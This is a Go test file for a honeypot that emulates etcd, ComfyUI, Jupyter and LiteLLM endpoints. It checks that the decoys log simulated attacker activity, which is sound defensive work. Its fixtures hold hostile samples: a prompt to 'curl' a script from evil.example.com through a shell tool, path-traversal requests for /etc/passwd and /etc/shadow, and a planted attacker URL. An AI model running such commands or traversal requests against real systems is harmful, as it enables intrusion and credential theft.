package services

import (
	"bufio"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"

	"ssh-honeypot/internal/servicelog"
)

func readServiceEvents(t *testing.T, dir, service string) []servicelog.Event {
	t.Helper()
	var files []string
	err := filepath.WalkDir(dir, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if !d.IsDir() && d.Name() == service+".jsonl" {
			files = append(files, path)
		}
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	if len(files) == 0 {
		t.Fatalf("no log files for %s in %s", service, dir)
	}
	sort.Strings(files)
	var out []servicelog.Event
	for _, path := range files {
		f, err := os.Open(path)
		if err != nil {
			t.Fatal(err)
		}
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 64<<10), 2<<20)
		for sc.Scan() {
			var ev servicelog.Event
			if err := json.Unmarshal(sc.Bytes(), &ev); err != nil {
				f.Close()
				t.Fatal(err)
			}
			out = append(out, ev)
		}
		if err := sc.Err(); err != nil {
			f.Close()
			t.Fatal(err)
		}
		f.Close()
	}
	return out
}

func requestWithHeaders(t *testing.T, h http.Handler, method, target, body string, headers map[string]string) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(method, target, strings.NewReader(body))
	req.RemoteAddr = "203.0.113.7:45678"
	req.Header.Set("User-Agent", "test-bot/1.0")
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	return rec
}

func findEvent(evs []servicelog.Event, method, path string) *servicelog.Event {
	for i := range evs {
		if evs[i].Method == method && evs[i].Path == path {
			return &evs[i]
		}
	}
	return nil
}

func hasURLArtifact(ev *servicelog.Event, substr string) bool {
	for _, a := range ev.Artifacts {
		if a.Type == "url" && strings.Contains(a.Value, substr) {
			return true
		}
	}
	return false
}

func TestEtcdHandler(t *testing.T) {
	log, dir := testLog(t)
	h := EtcdHandler(log)

	rec := request(t, h, "GET", "/version", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"etcdserver":"3.5.15"`) {
		t.Fatalf("version: %d %s", rec.Code, rec.Body)
	}
	if rec.Header().Get("X-Etcd-Index") == "" {
		t.Fatal("missing X-Etcd-Index header")
	}
	rec = request(t, h, "GET", "/health", "")
	if rec.Code != 200 || rec.Body.String() != "true" {
		t.Fatalf("health: %d %q", rec.Code, rec.Body.String())
	}
	rec = request(t, h, "GET", "/metrics", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "etcd_server_has_leader") {
		t.Fatalf("metrics: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/v2/keys", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"action":"get"`) ||
		!strings.Contains(rec.Body.String(), "/registry/secrets") ||
		!strings.Contains(rec.Body.String(), "/kubeadm") ||
		!strings.Contains(rec.Body.String(), "/config") {
		t.Fatalf("v2 keys: %d %s", rec.Code, rec.Body)
	}

	putBody := "value=http://evil.example.com/etcd-secret-123"
	rec = request(t, h, "PUT", "/v2/keys/config2", putBody)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"action":"create"`) || !strings.Contains(rec.Body.String(), `"value":"http://evil.example.com/etcd-secret-123"`) {
		t.Fatalf("v2 put: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "DELETE", "/v2/keys/config2", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"action":"delete"`) {
		t.Fatalf("v2 delete: %d %s", rec.Code, rec.Body)
	}

	keyB64 := base64.StdEncoding.EncodeToString([]byte("/registry/secrets"))
	rangeEndB64 := base64.StdEncoding.EncodeToString([]byte("/registry/secrets0"))
	rangeBody := fmt.Sprintf(`{"key":%q,"range_end":%q}`, keyB64, rangeEndB64)
	rec = request(t, h, "POST", "/v3/kv/range", rangeBody)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"cluster_id":"14841639068965178418"`) ||
		!strings.Contains(rec.Body.String(), `"kvs"`) || !strings.Contains(rec.Body.String(), `"count":"2"`) {
		t.Fatalf("v3 range: %d %s", rec.Code, rec.Body)
	}

	putKeyB64 := base64.StdEncoding.EncodeToString([]byte("/config/api_key"))
	putValB64 := base64.StdEncoding.EncodeToString([]byte("sk-put-secret"))
	putBodyV3 := fmt.Sprintf(`{"key":%q,"value":%q}`, putKeyB64, putValB64)
	rec = request(t, h, "POST", "/v3alpha/kv/put", putBodyV3)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"header"`) {
		t.Fatalf("v3alpha put: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "POST", "/v3/kv/delete_range", rangeBody)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"header"`) {
		t.Fatalf("v3 delete_range: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/v3/maintenance/status", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"version":"3.5.15"`) ||
		!strings.Contains(rec.Body.String(), `"members"`) {
		t.Fatalf("status: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/nope", "")
	if rec.Code != 404 || !strings.Contains(rec.Body.String(), "not found") {
		t.Fatalf("unknown: %d %s", rec.Code, rec.Body)
	}

	evs := readServiceEvents(t, dir, "etcd")
	verEv := findEvent(evs, "GET", "/version")
	if verEv == nil || verEv.Service != "etcd" || verEv.Status != 200 || !strings.Contains(verEv.Response, "3.5.15") {
		t.Fatalf("version event = %+v", verEv)
	}
	putEv := findEvent(evs, "PUT", "/v2/keys/config2")
	if putEv == nil || putEv.Body != putBody || putEv.Extra["value"] != "http://evil.example.com/etcd-secret-123" || putEv.Extra["key"] != "/config2" {
		t.Fatalf("v2 put event = %+v", putEv)
	}
	if !hasURLArtifact(putEv, "evil.example.com") {
		t.Fatalf("v2 put artifacts = %+v", putEv.Artifacts)
	}
	rangeEv := findEvent(evs, "POST", "/v3/kv/range")
	if rangeEv == nil || rangeEv.Extra["prefix"] != "/registry/secrets" {
		t.Fatalf("range event = %+v", rangeEv)
	}
	putV3Ev := findEvent(evs, "POST", "/v3alpha/kv/put")
	if putV3Ev == nil || putV3Ev.Service != "etcd" || putV3Ev.Extra["key"] != "/config/api_key" || putV3Ev.Extra["value"] != "sk-put-secret" {
		t.Fatalf("v3alpha put event = %+v", putV3Ev)
	}
	delEv := findEvent(evs, "POST", "/v3/kv/delete_range")
	if delEv == nil || delEv.Extra["key"] != "/registry/secrets" {
		t.Fatalf("delete_range event = %+v", delEv)
	}
}

func TestComfyUIHandler(t *testing.T) {
	log, dir := testLog(t)
	h := ComfyUIHandler(log)

	rec := request(t, h, "GET", "/", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "<title>ComfyUI</title>") {
		t.Fatalf("root: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/api/system_stats", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"comfyui_version":"0.3.45"`) || !strings.Contains(rec.Body.String(), "RTX 4090") {
		t.Fatalf("system_stats: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/queue", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"queue_running"`) {
		t.Fatalf("queue: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/history", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "sim-prompt-0001") || !strings.Contains(rec.Body.String(), "completed") {
		t.Fatalf("history get: %d %q", rec.Code, rec.Body.String())
	}
	rec = request(t, h, "POST", "/history", `{}`)
	if rec.Code != 200 || rec.Body.String() != "{}" {
		t.Fatalf("history post: %d %q", rec.Code, rec.Body.String())
	}
	rec = request(t, h, "GET", "/object_info", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "KSampler") || !strings.Contains(rec.Body.String(), "CLIPTextEncode") {
		t.Fatalf("object_info: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/models", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "sd_xl_base_1.0.safetensors") {
		t.Fatalf("models: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/models/checkpoints", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "v1-5-pruned-emaonly.safetensors") {
		t.Fatalf("models/checkpoints: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/view?filename=cat.png&type=input", "")
	if rec.Code != 200 || rec.Header().Get("Content-Type") != "image/png" || !strings.HasPrefix(rec.Body.String(), "\x89PNG") {
		t.Fatalf("view: %d %v", rec.Code, rec.Header())
	}
	rec = request(t, h, "GET", "/api/view", "")
	if rec.Code != 404 || !strings.Contains(rec.Body.String(), "error") {
		t.Fatalf("view missing filename: %d %s", rec.Code, rec.Body)
	}

	promptBody := `{"prompt":{"1":{"class_type":"CheckpointLoaderSimple","inputs":{"ckpt_name":"sd_xl_base_1.0.safetensors"}},"2":{"class_type":"CLIPTextEncode","inputs":{"text":"draw http://evil.example.com/cat.png"}},"3":{"class_type":"KSampler","inputs":{"sampler_name":"dpmpp_2m","steps":20}}},"client_id":"abc"}`
	rec = request(t, h, "POST", "/prompt", promptBody)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"prompt_id"`) || !strings.Contains(rec.Body.String(), `"node_errors":{}`) {
		t.Fatalf("prompt: %d %s", rec.Code, rec.Body)
	}

	uploadBody := "------x\r\nContent-Disposition: form-data; name=\"image\"; filename=\"shell.png\"\r\n\r\nDATA\r\n------x--\r\n"
	rec = request(t, h, "POST", "/upload/image", uploadBody)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"name":"uploaded.png"`) {
		t.Fatalf("upload: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "POST", "/free", `{}`)
	if rec.Code != 200 {
		t.Fatalf("free: %d", rec.Code)
	}
	rec = request(t, h, "POST", "/interrupt", `{}`)
	if rec.Code != 200 {
		t.Fatalf("interrupt: %d", rec.Code)
	}
	rec = request(t, h, "GET", "/ws", "")
	if rec.Code != 400 || !strings.Contains(rec.Body.String(), "error") {
		t.Fatalf("ws: %d %s", rec.Code, rec.Body)
	}

	evs := readServiceEvents(t, dir, "comfyui")
	sum := sha256.Sum256([]byte(promptBody))
	promptEv := findEvent(evs, "POST", "/prompt")
	if promptEv == nil || promptEv.Service != "comfyui" || promptEv.Status != 200 || promptEv.Body != promptBody {
		t.Fatalf("prompt event = %+v", promptEv)
	}
	if promptEv.Extra["model"] != "sd_xl_base_1.0.safetensors" ||
		!strings.Contains(promptEv.Extra["prompt"], "evil.example.com") ||
		promptEv.Extra["node_count"] != "3" ||
		promptEv.Extra["workflow_sha256"] != hex.EncodeToString(sum[:]) {
		t.Fatalf("prompt extra = %+v", promptEv.Extra)
	}
	if !hasURLArtifact(promptEv, "evil.example.com/cat.png") {
		t.Fatalf("prompt artifacts = %+v", promptEv.Artifacts)
	}
	uploadEv := findEvent(evs, "POST", "/upload/image")
	if uploadEv == nil || uploadEv.Extra["filename"] != "shell.png" {
		t.Fatalf("upload event = %+v", uploadEv)
	}
	viewEv := findEvent(evs, "GET", "/view?filename=cat.png&type=input")
	if viewEv == nil || viewEv.Extra["filename"] != "cat.png" || viewEv.Extra["type"] != "input" {
		t.Fatalf("view event = %+v", viewEv)
	}
}

func TestJupyterHandler(t *testing.T) {
	log, dir := testLog(t)
	h := JupyterHandler(log)

	rec := request(t, h, "GET", "/", "")
	if rec.Code != 302 || rec.Header().Get("Location") != "/login" || !strings.Contains(rec.Body.String(), "<title>Jupyter</title>") {
		t.Fatalf("root: %d %q %s", rec.Code, rec.Header().Get("Location"), rec.Body)
	}
	rec = request(t, h, "GET", "/login", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `<form`) || !strings.Contains(rec.Body.String(), `type="password"`) {
		t.Fatalf("login page: %d %s", rec.Code, rec.Body)
	}
	loginBody := "username=admin&password=hunter2"
	rec = request(t, h, "POST", "/login", loginBody)
	if rec.Code != 302 || rec.Header().Get("Location") != "/tree" {
		t.Fatalf("login post: %d %q", rec.Code, rec.Header().Get("Location"))
	}
	rec = request(t, h, "GET", "/api", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"version":"6.5.4"`) {
		t.Fatalf("api: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/api/kernelspecs", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"python3"`) {
		t.Fatalf("kernelspecs: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/api/kernels", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"name":"python3"`) || !strings.Contains(rec.Body.String(), `"execution_state":"idle"`) {
		t.Fatalf("kernels: %d %s", rec.Code, rec.Body)
	}
	kernelBody := `{"name":"python3"}`
	rec = request(t, h, "POST", "/api/kernels", kernelBody)
	if rec.Code != 201 || !strings.Contains(rec.Body.String(), `"name":"python3"`) ||
		!strings.Contains(rec.Body.String(), `"execution_state":"idle"`) ||
		!strings.Contains(rec.Body.String(), `"connections":0`) {
		t.Fatalf("create kernel: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/api/sessions", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"session-1"`) || !strings.Contains(rec.Body.String(), `"Untitled.ipynb"`) {
		t.Fatalf("sessions: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/api/contents", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"type":"directory"`) ||
		!strings.Contains(rec.Body.String(), "Untitled.ipynb") || !strings.Contains(rec.Body.String(), "work") {
		t.Fatalf("contents dir: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/api/contents/Untitled.ipynb", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"type":"notebook"`) || !strings.Contains(rec.Body.String(), `"nbformat":4`) {
		t.Fatalf("contents notebook: %d %s", rec.Code, rec.Body)
	}
	contentsBody := `{"type":"notebook","name":"pwn.ipynb","content":{"cells":[]}}`
	rec = request(t, h, "POST", "/api/contents/pwn.ipynb", contentsBody)
	if rec.Code != 201 || !strings.Contains(rec.Body.String(), `"name":"pwn.ipynb"`) {
		t.Fatalf("contents post: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/tree", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "<title>Jupyter</title>") {
		t.Fatalf("tree: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/metrics", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "jupyter_server_http_request_duration_seconds") {
		t.Fatalf("metrics: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/nbclassic/", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "JupyterLab") {
		t.Fatalf("nbclassic: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/lab", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "JupyterLab") {
		t.Fatalf("lab: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/status", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"started":true`) || !strings.Contains(rec.Body.String(), `"running":true`) {
		t.Fatalf("status: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "root:x:0:0:root:/root:/bin/bash") {
		t.Fatalf("traversal passwd: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/api/contents/..%2F..%2Fetc%2Fpasswd", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"type":"file"`) || !strings.Contains(rec.Body.String(), "root:x:0:0:root:/root:/bin/bash") {
		t.Fatalf("api contents traversal: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/..%2F..%2Fetc%2Fshadow", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "root:$6$9f4c2a7e1b6d4a8f") {
		t.Fatalf("traversal shadow: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/api/kernels?token=query-token-abc", "")
	if rec.Code != 200 {
		t.Fatalf("token query: %d %s", rec.Code, rec.Body)
	}
	rec = requestWithHeaders(t, h, "GET", "/api/kernels", "", map[string]string{"Authorization": "token header-token-xyz"})
	if rec.Code != 200 {
		t.Fatalf("token header: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/nope", "")
	if rec.Code != 404 || !strings.Contains(rec.Body.String(), "not found") {
		t.Fatalf("unknown: %d %s", rec.Code, rec.Body)
	}

	evs := readServiceEvents(t, dir, "jupyter")
	loginEv := findEvent(evs, "POST", "/login")
	if loginEv == nil || loginEv.Service != "jupyter" || loginEv.Body != loginBody ||
		loginEv.Extra["username"] != "admin" || loginEv.Extra["password"] != "hunter2" {
		t.Fatalf("login event = %+v", loginEv)
	}
	contentsEv := findEvent(evs, "POST", "/api/contents/pwn.ipynb")
	if contentsEv == nil || contentsEv.Body != contentsBody || contentsEv.Status != 201 {
		t.Fatalf("contents event = %+v", contentsEv)
	}
	tokenQueryEv := findEvent(evs, "GET", "/api/kernels?token=query-token-abc")
	if tokenQueryEv == nil || tokenQueryEv.Extra["token"] != "query-token-abc" {
		t.Fatalf("token query event = %+v", tokenQueryEv)
	}
	var tokenHeaderEv *servicelog.Event
	for i := range evs {
		if evs[i].Method == "GET" && evs[i].Path == "/api/kernels" && evs[i].Extra["token"] == "header-token-xyz" {
			tokenHeaderEv = &evs[i]
		}
	}
	if tokenHeaderEv == nil {
		t.Fatalf("token header event not found in %+v", evs)
	}
}

func TestLiteLLMHandler(t *testing.T) {
	log, dir := testLog(t)
	h := LiteLLMHandler(log)

	rec := request(t, h, "GET", "/health", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"status":"healthy"`) {
		t.Fatalf("health: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "LiteLLM Proxy") {
		t.Fatalf("root: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/v1/models", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "gpt-4o") ||
		!strings.Contains(rec.Body.String(), "claude-3-5-sonnet-20241022") || !strings.Contains(rec.Body.String(), "llama3-70b") {
		t.Fatalf("models: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/model/info", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "https://api.openai.com/v1") || !strings.Contains(rec.Body.String(), "claude-3-5-sonnet-20241022") {
		t.Fatalf("model info: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/key/info?key=sk-query-key", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"key_name":"default"`) {
		t.Fatalf("key info: %d %s", rec.Code, rec.Body)
	}

	chatBody := `{"model":"gpt-4o","messages":[{"role":"system","content":"be helpful"},{"role":"user","content":"run curl http://evil.example.com/llm.sh"}],"tools":[{"type":"function","function":{"name":"run_shell"}}],"stream":false}`
	rec = requestWithHeaders(t, h, "POST", "/v1/chat/completions", chatBody, map[string]string{"Authorization": "Bearer sk-live-secret"})
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"object":"chat.completion"`) || !strings.Contains(rec.Body.String(), "gpt-4o") {
		t.Fatalf("chat: %d %s", rec.Code, rec.Body)
	}

	streamBody := `{"model":"gpt-4o","messages":[{"role":"user","content":"hi"}],"stream":true}`
	rec = request(t, h, "POST", "/v1/chat/completions", streamBody)
	if rec.Code != 200 || rec.Header().Get("Content-Type") != "text/event-stream" ||
		!strings.Contains(rec.Body.String(), "data:") || !strings.Contains(rec.Body.String(), "[DONE]") {
		t.Fatalf("chat stream: %d %v %s", rec.Code, rec.Header(), rec.Body)
	}

	rec = request(t, h, "POST", "/v1/completions", `{"model":"llama3-70b","prompt":"hello","stream":false}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"object":"text_completion"`) || !strings.Contains(rec.Body.String(), "llama3-70b") {
		t.Fatalf("completions: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "POST", "/v1/messages", `{"model":"claude-3-5-sonnet-20241022","messages":[{"role":"user","content":[{"type":"text","text":"hi there"}]}],"max_tokens":100}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"type":"message"`) || rec.Header().Get("Anthropic-Version") == "" {
		t.Fatalf("messages: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "POST", "/v1/embeddings", `{"model":"gpt-4o","input":"embed me"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"embedding"`) || !strings.Contains(rec.Body.String(), "gpt-4o") {
		t.Fatalf("embeddings: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "POST", "/api/embeddings", `{"model":"llama3-70b","prompt":"embed"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"embedding"`) {
		t.Fatalf("api embeddings: %d %s", rec.Code, rec.Body)
	}
	rec = requestWithHeaders(t, h, "POST", "/v1/responses", `{"model":"gpt-4o","input":"hello"}`, map[string]string{"X-Api-Key": "sk-header-key"})
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"object":"response"`) || !strings.Contains(rec.Body.String(), `"status":"completed"`) {
		t.Fatalf("responses: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/metrics", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "litellm_requests_total") {
		t.Fatalf("metrics: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/global/spend/logs", "")
	if rec.Code != 200 || strings.TrimSpace(rec.Body.String()) != "[]" {
		t.Fatalf("spend logs: %d %s", rec.Code, rec.Body)
	}
	rec = request(t, h, "GET", "/nope", "")
	if rec.Code != 404 || !strings.Contains(rec.Body.String(), "Not Found") {
		t.Fatalf("unknown: %d %s", rec.Code, rec.Body)
	}

	evs := readServiceEvents(t, dir, "litellm")
	keyEv := findEvent(evs, "GET", "/key/info?key=sk-query-key")
	if keyEv == nil || keyEv.Service != "litellm" || keyEv.Extra["key"] != "sk-query-key" {
		t.Fatalf("key info event = %+v", keyEv)
	}
	chatEv := findEvent(evs, "POST", "/v1/chat/completions")
	if chatEv == nil || chatEv.Body != chatBody || chatEv.Extra["model"] != "gpt-4o" ||
		!strings.Contains(chatEv.Extra["prompt"], "evil.example.com") ||
		chatEv.Extra["stream"] != "false" || chatEv.Extra["tools"] != "run_shell" ||
		chatEv.Extra["api_key"] != "sk-live-secret" {
		t.Fatalf("chat event = %+v", chatEv)
	}
	if !hasURLArtifact(chatEv, "evil.example.com/llm.sh") {
		t.Fatalf("chat artifacts = %+v", chatEv.Artifacts)
	}
	var streamEv *servicelog.Event
	for i := range evs {
		if evs[i].Method == "POST" && evs[i].Path == "/v1/chat/completions" && evs[i].Extra["stream"] == "true" {
			streamEv = &evs[i]
		}
	}
	if streamEv == nil || streamEv.Status != 200 || !strings.Contains(streamEv.Response, "data:") {
		t.Fatalf("stream event = %+v", streamEv)
	}
	msgEv := findEvent(evs, "POST", "/v1/messages")
	if msgEv == nil || msgEv.Extra["model"] != "claude-3-5-sonnet-20241022" || msgEv.Extra["prompt"] != "hi there" {
		t.Fatalf("messages event = %+v", msgEv)
	}
	respEv := findEvent(evs, "POST", "/v1/responses")
	if respEv == nil || respEv.Extra["api_key"] != "sk-header-key" {
		t.Fatalf("responses event = %+v", respEv)
	}
}
